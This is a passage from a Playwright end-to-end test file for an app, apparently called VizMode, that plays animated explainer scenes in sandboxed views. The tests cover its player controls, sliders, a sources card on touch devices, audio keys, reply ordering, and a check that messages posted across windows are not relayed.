      // A page the frame navigated itself to would be this same window,
      // with the same opaque origin: its hello gets no port, and what it
      // posts the gate over the windows reaches no one.
      const second = await view.evaluate(
        () =>
          new Promise<string>((resolve) => {
            addEventListener("message", (e) => {
              if ((e.data as { kind?: string }).kind === "vizmode-gate-port") {
                resolve("given a port");
              }
            });
            parent.postMessage({ kind: "vizmode-gate-hello" }, "*");
            // A tool the gate lets the view call, named by a file no
            // build has, so its answer shows whether it was carried.
            parent.postMessage(
              {
                jsonrpc: "2.0",
                id: 9100,
                method: "tools/call",
                params: {
                  name: "scene_view_chunk",
                  arguments: { file: "math-0000000000000099.js" },
                },
              },
              "*",
            );
            setTimeout(() => resolve("no port"), 1000);
          }),
      );
      assert.equal(second, "no port");
      // A call the gate carried would arrive with no sign that it was
      // sent: "none came" can only be said over a stretch of time.
      await page.waitForTimeout(300);
      assert.deepEqual(
        called.filter((c) => c.includes("math-0000000000000099")),
        [],
        "the gate carried a call posted over the windows",
      );
    } finally {
      await app.close();
    }
  });

  void test("the scene_show view plays its reply's turn with no network and no generated code", async () => {
    const app = await appHost("app");
    const { page, client } = app;
    try {
      // Claude opens the reply's view first, then commits its beat. The
      // host shows the view only afterwards, as Desktop often does.
      const shown = await app.call("scene_show");
      await app.call("scene_beat", {
        library: { Steps: COMPONENT },
        params: {
          lr: {
            value: 0.3,
            min: 0,
            max: 1.2,
            label: "learning rate",
          },
        },
        script: [
          { say: "A loss curve, and the steps of descent." },
          {
            add: {
              id: "steps",
              use: "Steps",
              props: { lr: { $: "lr" } },
              click: { param: "lr", set: 0.6 },
            },
          },
          {
            add: {
              id: "lrSlider",
              use: "Slider",
              props: { param: "lr" },
              place: { at: "bottomRight", margin: 1.3 },
            },
          },
        ],
      });
      const view = await app.mount("reply", shown);
      await untilDrawn(view, 6);
      // The turn played whole, its picture at rest.
      await app.until("b1 never ended", (log) =>
        log.some((e) => e.kind === "ended" && e.beat === "b1"),
      );
      await page.screenshot({ path: app.shot("app.png") });

      // The player bar: one play/pause/replay button, and a turns menu
      // that is one flat list of "play from here", with no submenus.
      await view.waitForSelector('.transport button[aria-label$="(space)"]');
      await view.click('.transport button[aria-label="Chapters"]');
      await view.waitForSelector(".vm-menu [role=menuitem]");
      const menu = await view.evaluate(() => ({
        items: [...document.querySelectorAll(".vm-menu [role=menuitem]")].map(
          (e) => e.textContent,
        ),
        submenus: document.querySelectorAll(".vm-menu [aria-haspopup]").length,
      }));
      assert.equal(menu.submenus, 0, "the chapters menu has no submenus");
      assert.equal(menu.items.length, 1);
      await page.screenshot({ path: app.shot("app-menu.png") });
      await page.keyboard.press("Escape");
      // Closing the menu hands focus back to its button, a moment later;
      // wait for that, or it could take the focus from the slider below.
      await view.waitForSelector(".vm-menu", { state: "detached" });
      await view.waitForFunction(
        () => document.activeElement?.getAttribute("aria-label") === "Chapters",
      );

      // Dragging the slider reaches the model's context and the server.
      // The learning-rate slider, driven from the keyboard: End sets its maximum.
      await view.focus('.scene-control[role="slider"]');
      await page.keyboard.press("End");
      await page.waitForFunction(
        () =>
          (window as unknown as { contexts: unknown[] }).contexts.length > 0,
      );
      const contexts = await page.evaluate(() =>
        JSON.stringify((window as unknown as { contexts: unknown[] }).contexts),
      );
      assert.match(contexts, /the user set lr to 1\.2 \(on b1\)/);
      // The host hears of it at once, and the server by a call of its own.
      await app.until("the slider never reached the server", (log) =>
        log.some((e) => {
          const set = e as { param?: string; value?: unknown };
          return e.kind === "param" && set.param === "lr" && set.value === 1.2;
        }),
      );
      const snapshot = await client.callTool({
        name: "scene_get",
        arguments: {},
      });
      assert.match(JSON.stringify(snapshot.content), /set lr .*1\.2/);

      // Dragged with the mouse, past the start of its track: the minimum.
      const hit = (await (await view.$(
        '.scene-control[role="slider"]',
      ))!.boundingBox())!;
      await page.mouse.move(hit.x + hit.width - 12, hit.y + hit.height / 2);
      await page.mouse.down();
      await page.mouse.move(hit.x - 40, hit.y + hit.height / 2, { steps: 6 });
      await page.mouse.up();
      await page.waitForFunction(() =>
        JSON.stringify(
          (window as unknown as { contexts: unknown[] }).contexts,
        ).includes("set lr to 0 "),
      );
      await page.screenshot({ path: app.shot("app-slider.png") });

      // Clicking the steps themselves sets the rate, in the sandboxed
      // view as in the window, and reaches the model's context.
      await view.click('.scene-control.press[aria-label^="steps"]');
      await page.waitForFunction(() =>
        JSON.stringify(
          (window as unknown as { contexts: unknown[] }).contexts,
        ).includes("clicked steps (on b1)"),
      );
      // The press is heard before the next frame draws its value.
      await view.waitForFunction(
        () =>
          document
            .querySelector('.scene-control[role="slider"]')
            ?.getAttribute("aria-valuenow") === "0.6",
      );

      // Claude replaces the turn in the same reply: the reply's view,
      // which has no socket, finds the edit and shows the new version.
      // The replacement leaves its component out, which keeps it.
      const paths = () =>
        view.evaluate(() => document.querySelectorAll("svg.stage path").length);
      const before = await paths();
      const replaced = await app.call("scene_beat", {
        replace: "b1",
        params: { lr: { value: 0.3, min: 0, max: 1.2 } },
        script: [
          { say: "The steps of descent, now with a title." },
          { add: { id: "steps", use: "Steps", props: { lr: { $: "lr" } } } },
          {
            add: {
              id: "title",
              use: "Text",
              props: { text: "Descent", size: 0.6 },
              place: { at: "top" },
            },
          },
        ],
      });
      // The slider goes, and a title comes.
      await view.waitForFunction(
        (n) => document.querySelectorAll("svg.stage path").length !== n,
        before,
      );
      assert.equal(await view.$('.scene-control[role="slider"]'), null);
      await view.click('.transport button[aria-label="Chapters"]');
      assert.match(
        (await view.textContent(".vm-menu [role=menuitem]")) ?? "",
        /now with a title/,
      );
      await page.keyboard.press("Escape");
      await page.screenshot({ path: app.shot("app-edit.png") });

      // A conversation from before scene_show had a view on each beat.
      // A host that shows one again hands the view a beat's result, and
      // it shows that turn, as it did then. Such a result is stored as
      // it was, with the structured result a beat had until #174.
      const { beat, session } = (replaced._meta as Record<string, unknown>)[
        BEAT_META
      ] as { beat: string; session: string };
      const old = await app.mount("beat", {
        content: replaced.content,
        structuredContent: { ok: true, beat, session },
      });
      await untilDrawn(old, 6);
      assert.equal(await old.$(".reply-empty"), null);

      // The view reported how it ran, to the server's log.
      const log = await fs.readFile(
        path.join(app.home, "logs", "server.log"),
        "utf8",
      );
      assert.match(log, /view app: ready: 1 turns, components run interpreted/);

      assert.deepEqual(app.errors, []);
      assert.deepEqual(app.violations, []);
    } finally {
      await app.close();
    }
  });

  void test("the view draws and pulses texts made only of symbols, as the check that accepted them did", async () => {
    const app = await appHost("symbols");
    try {
      const shown = await app.call("scene_show");
      // The check shapes with the whole fonts, the view with the fonts
      // it carries; both must have these parts (#130).
      const beat = {
        library: {
          Hud: `import { component, z, text } from "vizmode";
export default component({
  props: z.object({ lives: z.number() }),
  render: (p) => [
    text("\\u2665".repeat(p.lives), { key: "lives", size: 0.6, at: [0, 1], fill: "red" }),
    text("\\u2665", { key: "drop", size: 0.5, at: [2.5, 1], fill: "pink" }),
    text("\\u2605 Score 12", { key: "score", size: 0.5, at: [0, 0] }),
  ],
});`,
        },
        script: [
          { say: "Three lives, a falling heart, and the score." },
          { add: { id: "game", use: "Hud", props: { lives: 3 } } },
          { pulse: "game.lives", at: "lives" },
          { pulse: "game.drop", at: "heart" },
          { pulse: "game.score", at: "score" },
        ],
      };
      const checked = await app.call("scene_beat", { ...beat, draft: true });
      assert.match(
        JSON.stringify(checked.content),
        /ok: draft d[0-9a-f]{6} would commit with no warnings/,
      );
      await app.call("scene_beat", beat);
      const view = await app.mount("reply", shown);
      await app.until("b1 never ended", (log) =>
        log.some((e) => e.kind === "ended" && e.beat === "b1"),
      );
      await untilDrawn(view, 4);
      await app.page.screenshot({ path: app.shot("app-symbols.png") });
      const errors = (await app.events()).filter((e) => e.kind === "error");
      assert.deepEqual(errors, [], "the view drew every part the beat names");
      assert.deepEqual(app.errors, []);
    } finally {
      await app.close();
    }
  });

  void test("a component that imports the story's data draws in the view, interpreted, and each beat with its own (#200)", async () => {
    const app = await appHost("data");
    try {
      const shown = await app.call("scene_show");
      const islands = [
        [
          [-3, -1],
          [-1, -1.5],
          [-0.5, 1],
          [-2.5, 1.5],
        ],
        [
          [1, -1],
          [3, -0.5],
          [2, 1.5],
        ],
      ];
      await app.call("scene_beat", {
        library: {
          Coast: `import coasts from "data:coasts";
import { component, z, polygon } from "vizmode";
export default component({
  props: z.object({}),
  render: () => coasts.map((c, i) => polygon(c, { key: "c" + i, fill: "teal" })),
});`,
        },
        data: { coasts: islands },
        script: [
          { say: "Two islands." },
          { add: { id: "map", use: "Coast", props: {} } },
        ],
      });
      // Then a third island, from that beat on; the first keeps its two.
      await app.call("scene_beat", {
        data: {
          coasts: [
            ...islands,
            [
              [-1, -3],
              [1, -3],
              [0, -2],
            ],
          ],
        },
        script: [{ say: "And a third rises." }],
      });
      const view = await app.mount("reply", shown);
      const drawn = () =>
        view.evaluate(
          () =>
            [...document.querySelectorAll("svg.stage path")].filter((p) =>
              /teal|#[0-9a-f]{6}/i.test(p.getAttribute("fill") ?? ""),
            ).length,
        );
      await app.until("b2 never ended", (log) =>
        log.some((e) => e.kind === "ended" && e.beat === "b2"),
      );
      await untilDrawn(view, 2);
      assert.ok((await drawn()) >= 3, "the third island drawn at b2");
      await app.page.screenshot({ path: app.shot("app-data.png") });
      const errors = (await app.events()).filter((e) => e.kind === "error");
      assert.deepEqual(errors, []);
      assert.deepEqual(app.errors, []);
      const log = await fs.readFile(
        path.join(app.home, "logs", "server.log"),
        "utf8",
      );
      assert.match(log, /components run interpreted/);
    } finally {
      await app.close();
    }
  });

  void test("a view older than its server says nothing of it while it can draw the story", async () => {
    // Claude keeps a conversation's view from when it first showed it;
    // the server has been deployed since, as it is several times a day.
    const app = await appHost("older-known", undefined, olderServer(false));
    try {
      const shown = await app.call("scene_show");
      await app.call("scene_beat", dotBeat("a", -2, 5));
      await app.call("scene_beat", dotBeat("b", 2, 5));
      const view = await app.mount("reply", shown);
      await app.until("b2 never ended", (log) =>
        log.some((e) => e.kind === "ended" && e.beat === "b2"),
      );
      assert.equal(await view.locator(".bar-notice").count(), 0);
      assert.deepEqual(
        (await app.events()).filter((e) => e.kind === "error"),
        [],
      );
      assert.deepEqual(app.errors, []);
    } finally {
      await app.close();
    }
  });

  void test("a view older than its server, meeting a turn it can't draw, says so in its bar and draws the rest whole", async () => {
    const app = await appHost("older-unknown", undefined, olderServer(true));
    const { page } = app;
    try {
      const shown = await app.call("scene_show");
      await app.call("scene_beat", dotBeat("a", -2, 5));
      await app.call("scene_beat", dotBeat("b", 2, 5));
      const view = await app.mount("reply", shown);
      const notice = view.locator(".bar .bar-notice");
      await notice.waitFor();
      assert.equal(
        await notice.textContent(),
        "This view is from an older VizMode and can't show part of this scene. Reopen the conversation to see all of it.",
      );
      await app.until("b2 never ended", (log) =>
        log.some((e) => e.kind === "ended" && e.beat === "b2"),
      );
      // What it knows is drawn: both dots and their labels.
      await untilDrawn(view, 3);
      assert.deepEqual(app.errors, []);
      // In the bar, below the scene: none of the picture is covered.
      const placed = async () => {
        const frame = (await view.locator(".frame").boundingBox())!;
        const box = (await notice.boundingBox())!;
        assert.ok(box.y >= frame.y + frame.height - 0.5, "below the scene");
        const viewer = (await view.locator(".viewer").boundingBox())!;
        return viewer;
      };
      const frameEl = page.locator('iframe[name="reply"]');
      for (const width of [960, 390]) {
        await frameEl.evaluate((f, w) => {
          (f as HTMLIFrameElement).style.width = `${w}px`;
        }, width);
        for (const theme of ["dark", "light"] as const) {
          await app.theme("reply", theme);
          // Laid out at its width and faded to its theme.
          await view.waitForFunction(
            ([w, t]) =>
              innerWidth === w && document.documentElement.dataset.theme === t,
            [width, theme] as const,
          );
          await still(view);
          const clip = await placed();
          await page.screenshot({
            path: app.shot(
              `older-view-${width === 960 ? "desktop" : "phone"}-${theme}.png`,
            ),
            clip: {
              x: clip.x,
              y: clip.y,
              width: clip.width,
              height: clip.height,
            },
          });
        }
      }
    } finally {
      await app.close();
    }
  });

  void test("a caption's footnote mark, a cited node's badge and the closing sources card open their sources through the host", async () => {
    const app = await appHost("sources");
    const { page } = app;
    try {
      const shown = await app.call("scene_show");
      await app.call("scene_beat", {
        story: {
          sources: {
            guide: {
              title: "A field guide",
              by: "A. Author",
              year: 2020,
              url: "https://example.org/guide",
            },
            book: { title: "A book with no page", by: "B. Writer", year: 1990 },
          },
          sourcesCard: true,
        },
        script: [
          {
            add: {
              id: "claim",
              use: "Box",
              props: { label: "A claim" },
              cite: "guide",
            },
          },
          // Said until the mark has been tapped, however long that takes.
          ...outlasting(
            {
              say: "This claim comes from a field guide and a book, and the next pause is long enough to tap it.",
              cite: ["guide", "book"],
            },
            CHARS_PER_SECOND,
          ),
        ],
      });
      await app.call("scene_beat", { script: [{ say: "So it is." }] });
      const view = await app.mount("reply", shown);
      // The line plays with its marks: [1] a link, [2] not, read as they
      // first show, and [1] tapped while the turn still plays.
      const marks = await view.waitForFunction(() => {
        const link = document.querySelector(".caption a.mark");
        const plain = document.querySelector(".caption span.mark");
        return link !== null && plain !== null
          ? [link.textContent, plain.textContent]
          : null;
      });
      await view.locator(".caption a.mark").click();
      assert.deepEqual(await marks.jsonValue(), ["[1]", "[2]"]);
      await page.screenshot({ path: app.shot("app-sources-caption.png") });
      await page.waitForFunction(
        () => (window as unknown as { opened: string[] }).opened.length === 1,
      );
      // The tap left the story playing: gone on to its last turn, it
      // plays to its end by itself, which shows the card.
      await view.locator(".scrubber [role=slider]").press("ArrowRight");
      const card = view.getByRole("dialog", { name: "Sources" });
      await card.waitFor();
      assert.deepEqual(await card.locator(".source-n").allTextContents(), [
        "1",
        "2",
      ]);
      // It came without taking the focus, as nobody asked for it.
      assert.equal(
        await view.evaluate(
          () => document.activeElement?.closest("[role=dialog]") ?? null,
        ),
        null,
      );
      await page.screenshot({ path: app.shot("app-sources-card.png") });
      await card.locator("a.vm-list-row").click();
      // Closed, the card shows the picture, whose badge opens the source.
      await card.getByRole("button", { name: "Close the sources" }).click();
      await card.waitFor({ state: "detached" });
      await view.locator(".cite-link").click();
      await page.waitForFunction(
        () => (window as unknown as { opened: string[] }).opened.length === 3,
      );
      const opened = await page.evaluate(
        () => (window as unknown as { opened: string[] }).opened,
      );
      assert.deepEqual(opened, [
        "https://example.org/guide",
        "https://example.org/guide",
        "https://example.org/guide",
      ]);
      // None of it left the view or paused the story under it.
      assert.equal(
        await view.evaluate(() => location.href.startsWith("about:")),
        true,
      );
      assert.deepEqual(app.errors, []);
      assert.deepEqual(app.violations, []);
    } finally {
      await app.close();
    }
  });

  // The user, on an iPad: "I can't scroll the sources card that appears
  // at the end of a video." Inline in Claude nothing scrolls inside a
  // view, so the card turns in pages instead, by touch, in both
  // engines, on an iPad and a phone, inline and in fullscreen.
  for (const engine of ["chromium", "webkit"] as const) {
    for (const device of CARD_DEVICES) {
      void test(`the sources card turns its pages by touch and never scrolls: ${engine}, ${device.name}`, async () => {
        await cardByTouch(engine, device);
      });
    }
  }

  // A phone's inline view is a strip some 200 pixels tall, where even
  // three sources take two pages; everywhere else they show whole.
  for (const engine of ["chromium", "webkit"] as const) {
    for (const device of CARD_DEVICES) {
      void test(`a short list of sources shows whole, with no pager, but in a phone's inline strip: ${engine}, ${device.name}`, async () => {
        const app = await appHost(
          `card-three-${engine}-${device.name}`,
          device.viewport,
          undefined,
          { engine, touch: true },
        );
        try {
          const shown = await app.call("scene_show");
          await app.call("scene_beat", citingBeat(3, false));
          const view = await app.mount("card", shown);
          const card = await cardOf(view, app.page);
          for (const mode of ["inline", "fullscreen"] as const) {
            const size =
              mode === "inline" ? inlineSize(device) : device.viewport;
            await app.display("card", mode, size);
            const at = `${engine} ${device.name} ${mode}`;
            const seen = await measured(view, card, size);
            assert.ok(seen.whole, at);
            if (device.name === "phone" && mode === "inline") {
              assert.equal(seen.marker, "1 of 2", at);
              const numbers = [...seen.numbers];
              await card.getByRole("button", { name: "Next sources" }).tap();
              const two = await cardAt(card, "2 of 2");
              assert.ok(two.whole, at);
              numbers.push(...two.numbers);
              assert.deepEqual(numbers, [1, 2, 3], at);
            } else {
              assert.deepEqual(seen.numbers, [1, 2, 3], at);
              assert.equal(seen.marker, null, `${at}: no pager`);
            }
            await app.page.screenshot({
              path: app.shot(
                `card-three-${engine}-${device.name}-${mode}-dark.png`,
              ),
              clip: (await app.page
                .locator('iframe[name="card"]')
                .boundingBox())!,
            });
          }
          assert.deepEqual(pageErrors(app.errors), []);
        } finally {
          await app.close();
        }
      });
    }
  }

  void test("a key in the reply's view sounds its note, never pausing, and reaches the model's context", async () => {
    const app = await appHost("keys");
    const { page } = app;
    try {
      // Every source the view starts, as the pitch of its samples: the
      // session has no voice, so each one is a key's note.
      await page.addInitScript(() => {
        const w = window as unknown as { heard?: number[] };
        w.heard = [];
        const Base = window.AudioContext;
        window.AudioContext = class extends Base {
          override createBufferSource(): AudioBufferSourceNode {
            const src = super.createBufferSource();
            const start = src.start.bind(src);
            src.start = (when?: number, offset?: number) => {
              const b = src.buffer;
              const d = b?.getChannelData(0).subarray(0, 8192) ?? [];
              let crossings = 0;
              for (let i = 1; i < d.length; i++) {
                if (d[i - 1]! < 0 !== d[i]! < 0) {
                  crossings++;
                }
              }
              const hz = (crossings / 2) * ((b?.sampleRate ?? 0) / 8192);
              w.heard!.push(Math.round(69 + 12 * Math.log2(hz / 440)));
              start(when, offset);
            };
            return src;
          }
        };
      });
      const shown = await app.call("scene_show");
      // For as long as the test takes: nothing but the key can stop it.
      const [line, ...more] = outlasting(
        {
          say: "Play the keyboard yourself while this line goes on, for as long as it takes to say.",
        },
        CHARS_PER_SECOND,
      );
      await app.call("scene_beat", {
        script: [
          line,
          {
            add: {
              id: "kb",
              use: "Keyboard",
              props: { from: "C4", to: "B4" },
              click: { play: true },
            },
          },
          ...more,
        ],
      });
      const view = await app.mount("reply", shown);
      const e4 = '.scene-control.key[aria-label="kb: play E4"]';
      await view.waitForSelector(e4);
      await view.waitForFunction(
        () =>
          document.querySelector('.transport button[aria-label^="Pause"]') !==
          null,
      );
      await view.click(e4);
      await view.waitForFunction(
        () =>
          ((window as unknown as { heard: number[] }).heard.length ?? 0) > 0,
      );
      assert.deepEqual(
        await view.evaluate(
          () => (window as unknown as { heard: number[] }).heard,
        ),
        [64],
        "E4 sounds in the sandboxed view",
      );
      await page.waitForFunction(() =>
        JSON.stringify(
          (window as unknown as { contexts: unknown[] }).contexts,
        ).includes("played E4 on kb (on b1)"),
      );
      await app.until("the key never reached the log", (log) =>
        log.some(
          (e) => e.kind === "click" && (e as { notes?: string }).notes === "E4",
        ),
      );
      // Its press heard everywhere, the key has done all it does. Play
      // here would say it paused the turn, and Replay that the turn
      // ended, which it can't within the test.
      const button = view.locator('.transport button[aria-label$="(space)"]');
      assert.equal(
        await button.getAttribute("aria-label"),
        "Pause (space)",
        `the turn plays on: ${await shownBy(view)}`,
      );
      assert.deepEqual(
        (await app.events())
          .filter((e) => e.kind === "pause" || e.kind === "ended")
          .map((e) => `${e.kind} ${e.beat}`),
        [],
        "nothing paused the turn, and it has not ended",
      );
      assert.deepEqual(app.errors, []);
      assert.deepEqual(app.violations, []);
    } finally {
      await app.close();
    }
  });

  void test("each reply is one view that plays its own turns in order, after the reply above", async () => {
    // Tall enough for two views, one below the other, both in sight.
    const app = await appHost("replies", { width: 1000, height: 1300 });
    const { page } = app;
    /**
     * Where a view's player is, and how long the story it shows is:
     * a view resting at the end of its own reply's last turn reads
     * less than the whole story once a later reply has added more.
     */
    const position = (view: Awaited<ReturnType<typeof app.mount>>) =>
      view.evaluate(() => {
        const thumb = document.querySelector(".scrubber [role=slider]");
        return {
          now: Number(thumb?.getAttribute("aria-valuenow")),
          max: Number(thumb?.getAttribute("aria-valuemax")),
        };
      });
    const plays = (log: LoggedEvent[]) =>
      log
        .filter((e) => e.kind === "play" || e.kind === "ended")
        .map((e) => `${e.kind} ${e.beat}`);
    try {
      // The first reply opens its view before it has drawn anything.
      // The view says, quietly, that the scene is coming.
      const first = await app.call("scene_show");
      const one = await app.mount("reply-1", first);
      await one.waitForSelector(".reply-empty.alone");
      assert.match(
        (await one.textContent(".reply-empty")) ?? "",
        /The scene is on its way/,
      );
      const frameOne = await one.frameElement();
      await frameOne.screenshot({ path: app.shot("reply-waiting-dark.png") });
      await app.theme("reply-1", "light");
      await one.waitForFunction(
        () => document.documentElement.dataset.theme === "light",
      );
      await frameOne.screenshot({ path: app.shot("reply-waiting-light.png") });
      await app.theme("reply-1", "dark");

      // Three beats in the reply. The one view plays each as it comes,
      // in order, without cutting one off for the next.
      await app.call("scene_beat", dotBeat("a", -5, 4));
      await app.call("scene_beat", dotBeat("b", -2, 4));
      // The third talks on until the next reply has opened its view and
      // waits for it.
      await app.call("scene_beat", longBeat("c", 1));
      await app.until("c never started", (log) =>
        plays(log).includes("play b3"),
      );
      const cEnds = await endOfOutlasting(one);
      await settled(one);
      await frameOne.screenshot({ path: app.shot("reply-playing-dark.png") });
      await app.theme("reply-1", "light");
      await settled(one);
      await frameOne.screenshot({ path: app.shot("reply-playing-light.png") });
      await app.theme("reply-1", "dark");

      // The next reply opens its own view while the first still plays.
      // Its turn waits for the reply above to finish.
      const second = await app.call("scene_show");
      const two = await app.mount("reply-2", second);
      // Until its first beat, it shows the scene as the reply found it,
      // and says more is coming.
      await two.waitForSelector(".reply-empty.over");
      await (
        await two.frameElement()
      ).screenshot({
        path: app.shot("reply-waiting-more.png"),
      });
      await app.call("scene_beat", dotBeat("d", 4, 4));
      await two.waitForSelector(".start-note");
      assert.match(
        (await two.textContent(".start-note")) ?? "",
        /Plays after the turn above/,
      );
      await (
        await two.frameElement()
      ).screenshot({
        path: app.shot("reply-after-above.png"),
      });
      assert.ok(!plays(await app.events()).includes("play b4"), "d waits");
      // Seen to wait, it is let go on: the first view plays c's last
      // seconds, and ends it by itself.
      await playOnFromNear(one, cEnds);
      const log = await app.until("d never ended", (l) =>
        plays(l).includes("ended b4"),
      );
      // Each time it is taken nearer its end, c says again that it plays.
      const told = plays(log).filter(
        (e, i, all) => e !== "play b3" || all[i - 1] !== e,
      );
      assert.deepEqual(told, [
        "play b1",
        "ended b1",
        "play b2",
        "ended b2",
        "play b3",
        "ended b3",
        "play b4",
        "ended b4",
      ]);
      // Each reply's view said when it opened, so the next could wait.
      assert.deepEqual(
        log.filter((e) => e.kind === "open").map((e) => [e.reply, e.beat]),
        [
          [0, "b1"],
          [1, "b4"],
        ],
      );
      // The first view stopped at the end of its reply; the second plays
      // only its own turn and rests at the story's end.
      const p1 = await position(one);
      const p2 = await position(two);
      assert.ok(p1.now < p1.max - 0.5, JSON.stringify(p1));
      assert.ok(Math.abs(p2.now - p2.max) < 0.05, JSON.stringify(p2));

      // A third reply forgets scene_show. Its beat still commits, and
      // the view of the latest reply, the second, plays it.
      await app.call("scene_beat", dotBeat("e", 6, 4));
      const after = await app.until("e never ended", (l) =>
        plays(l).includes("ended b5"),
      );
      assert.deepEqual(plays(after).slice(-2), ["play b5", "ended b5"]);
      assert.equal(
        plays(after).filter((x) => x === "play b5").length,
        1,
        "one view played it",
      );
      const q1 = await position(one);
      const q2 = await position(two);
      assert.ok(Math.abs(q1.now - p1.now) < 0.05, "the first view stayed put");
      assert.ok(Math.abs(q2.now - q2.max) < 0.05, JSON.stringify(q2));
      await page.screenshot({ path: app.shot("replies.png") });

      // A reply that opens its view and then commits nothing: once the
      // next reply begins, its view says so over the scene it found,
      // rather than waiting for ever.
      const third = await app.mount("reply-3", await app.call("scene_show"));
      await third.waitForSelector(".reply-empty.over");
      await app.call("scene_show");
      await third.waitForFunction(
        () =>
          document.querySelector(".reply-empty")?.textContent ===
          "Nothing was added to the scene in this reply",
      );

      assert.deepEqual(app.errors, []);
      assert.deepEqual(app.violations, []);
    } finally {
      await app.close();
    }
  });

  void test("a later reply's view plays only the turns it added, even when it fixes an earlier one", async () => {
    // As in a conversation: a reply's view plays, the user reads it and
    // writes back, and only then does the next reply open its view.
    const app = await appHost("later", { width: 1000, height: 1300 });
    const plays = (log: LoggedEvent[]) =>
      log
        .filter((e) => e.kind === "play" || e.kind === "ended")
        .map((e) => `${e.kind} ${e.beat}`);
    try {
      const one = await app.mount("reply-1", await app.call("scene_show"));
      await one.waitForSelector(".reply-empty");
      await app.call("scene_beat", dotBeat("a", -4, 4));
      await app.call("scene_beat", dotBeat("b", -1, 4));
      await app.until("b never ended", (l) => plays(l).includes("ended b2"));
      // The next view opens where the user is, which the first says once
      // it rests at b2's end.
      await app.until("the first view never said where it rests", (l) =>
        l.some((e) => e.kind === "transport" && e.beat === "b2"),
      );

      const two = await app.mount("reply-2", await app.call("scene_show"));
      await two.waitForSelector(".reply-empty.over");
      // The follow-up fixes the first turn, then adds one. The fix
      // changes the scene, but the view plays only what this reply
      // added, not the story again from the fix; and the first reply's
      // view, whose turn it fixed, stays quiet.
      await app.call("scene_beat", { replace: "b1", ...dotBeat("a", -5, 4) });
      await app.call("scene_beat", dotBeat("c", 2, 4));
      await app.until("c never ended", (l) => plays(l).includes("ended b3"));
      // The first view has had the fix since before b3 played: settled,
      // it shows no Pause, so it played nothing of it.
      await settled(one);
      assert.equal(
        await one.locator('.transport button[aria-label^="Pause"]').count(),
        0,
        "the first reply's view stays quiet",
      );
      const log = await app.until("settled", () => true);
      // The second view played b3 alone: nothing of the first reply again.
      assert.deepEqual(plays(log), [
        "play b1",
        "ended b1",
        "play b2",
        "ended b2",
        "play b3",
        "ended b3",
      ]);
      assert.deepEqual(app.errors, []);
    } finally {
      await app.close();
    }
  });
});

/**
 * What a view's play button said, in order, and whether the Play over
 * the scene ever showed: run in every frame, so each view keeps its own.
 */
function watchButtons(): void {
  const seen: string[] = [];
  (window as unknown as { buttons: string[] }).buttons = seen;
  new MutationObserver(() => {
    const label = document
      .querySelector(".transport button[aria-label$='(space)']")
      ?.getAttribute("aria-label");
    if (label != null && seen.at(-1) !== label) {
      seen.push(label);
    }
    if (
      document.querySelector(".start-box .start") !== null &&
      seen.at(-1) !== "the Play overlay"
    ) {
      seen.push("the Play overlay");
    }
  }).observe(document, {
    subtree: true,
    childList: true,
    attributes: true,
    attributeFilter: ["aria-label"],
  });
}

/** What a view's play button has said so far. */
const buttonsOf = (view: Frame) =>
  view.evaluate(() => (window as unknown as { buttons: string[] }).buttons);

/**
 * The user leaves the page and comes back, as switching tabs does: the
 * page is hidden, then visible again. In a frame it is all a view can
 * see of the user leaving.
 */
async function leaveAndReturn(view: Frame): Promise<void> {
  for (const state of ["hidden", "visible"]) {
    await view.evaluate((s) => {
      Object.defineProperty(document, "visibilityState", {
        configurable: true,
        get: () => s,
      });
      document.dispatchEvent(new Event("visibilitychange"));
    }, state);
  }
}

/** Where a view's playhead is, in seconds into the story. */
const positionOf = (view: Frame) =>
  view.evaluate(() =>
    Number(
      document
        .querySelector(".scrubber [role=slider]")
        ?.getAttribute("aria-valuenow"),
    ),
  );

/**
 * Where a view's playhead is drawn, once the view has had two frames:
 * a pause shows its Play at once, but sets the scrubber on the view's
 * next frame, before the browser paints, and while the story played
 * the scrubber took the time only ten times a second.
 */
const drawnPositionOf = async (view: Frame) => {
  await view.evaluate(
    () =>
      new Promise((r) => requestAnimationFrame(() => requestAnimationFrame(r))),
  );
  return positionOf(view);
};

/**
 * The order a session's views played its turns in, as the server has it
 * from their events, read through the view's own tool.
 */
async function playsOf(
  callTool: (params: {
    name: string;
    arguments: Record<string, unknown>;
  }) => Promise<unknown>,
  session: string,
): Promise<string[]> {
  const r = (await callTool({
    name: "scene_view_state",
    arguments: { session },
  })) as { structuredContent?: { playback?: unknown } };
  const times = (r.structuredContent?.playback ?? {}) as Record<
    string,
    { played?: string; ended?: string }
  >;
  return Object.entries(times)
    .flatMap(([b, t]) => [
      ...(t.played === undefined ? [] : [[t.played, `play ${b}`] as const]),
      ...(t.ended === undefined ? [] : [[t.ended, `ended ${b}`] as const]),
    ])
    .sort(([x], [y]) => x.localeCompare(y))
    .map(([, e]) => e);
}

/**
 * A server the conversation's views talk to, as far as these tests need
 * one: views of replies, beats committed into their explainer, and
 * what the views did, from the server's log of it.
 */
interface Backend {
  readonly host: Awaited<ReturnType<typeof hostPage>>;
  show(): Promise<{ content?: unknown; structuredContent?: unknown }>;
  beat(b: Record<string, unknown>): Promise<void>;
  /** Each turn's last play and end, in order. */
  plays(): Promise<string[]>;
  /** Waits until the plays include `last`. */
  until(last: string): Promise<string[]>;
  /** What the views reported of how their chunks came, from the server's log. */
  chunks(): Promise<string[]>;
  close(): Promise<void>;
}

function backend(
  host: Backend["host"],
  show: Backend["show"],
  beat: Backend["beat"],
  plays: Backend["plays"],
  log: () => Promise<string>,
  close: Backend["close"],
): Backend {
  return {
    host,
    show,
    beat,
    plays,
    chunks: async () =>
      [...(await log()).matchAll(/chunk [^"\\\n]+/g)].map((m) => m[0]),
    until: async (last) => {
      const deadline = Date.now() + STATE_MS;
      while (true) {
        const seen = await plays();
        if (seen.includes(last)) {
          return seen;
        }
        assert.ok(
          Date.now() < deadline,
          `${last} never came: ${seen.join(", ")}`,
        );
        await new Promise((r) => setTimeout(r, 250));
      }
    },
    close,
  };
}

/** The local server, as Claude Desktop runs it. */
async function localBackend(): Promise<Backend> {
  const app = await appHost("turns", { width: 1000, height: 1300 });
  let session = "";
  return backend(
    app,
    async () => {
      const r = await app.call("scene_show");
      session = (r.structuredContent as { session: string }).session;
      return r;
    },
    async (b) => {
      await app.call("scene_beat", b);
    },
    () => playsOf((p) => app.client.callTool(p), session),
    () =>
      fs
        .readFile(path.join(app.home, "logs", "server.log"), "utf8")
        .catch(() => ""),
    () => app.close(),
  );
}

/**
 * The hosted service, started once for the file's tests when the first
 * asks for it, and stopped as the file ends: it takes 3–8 s to start,
 * and was started eight times a run. Each test signs in as someone new.
 */
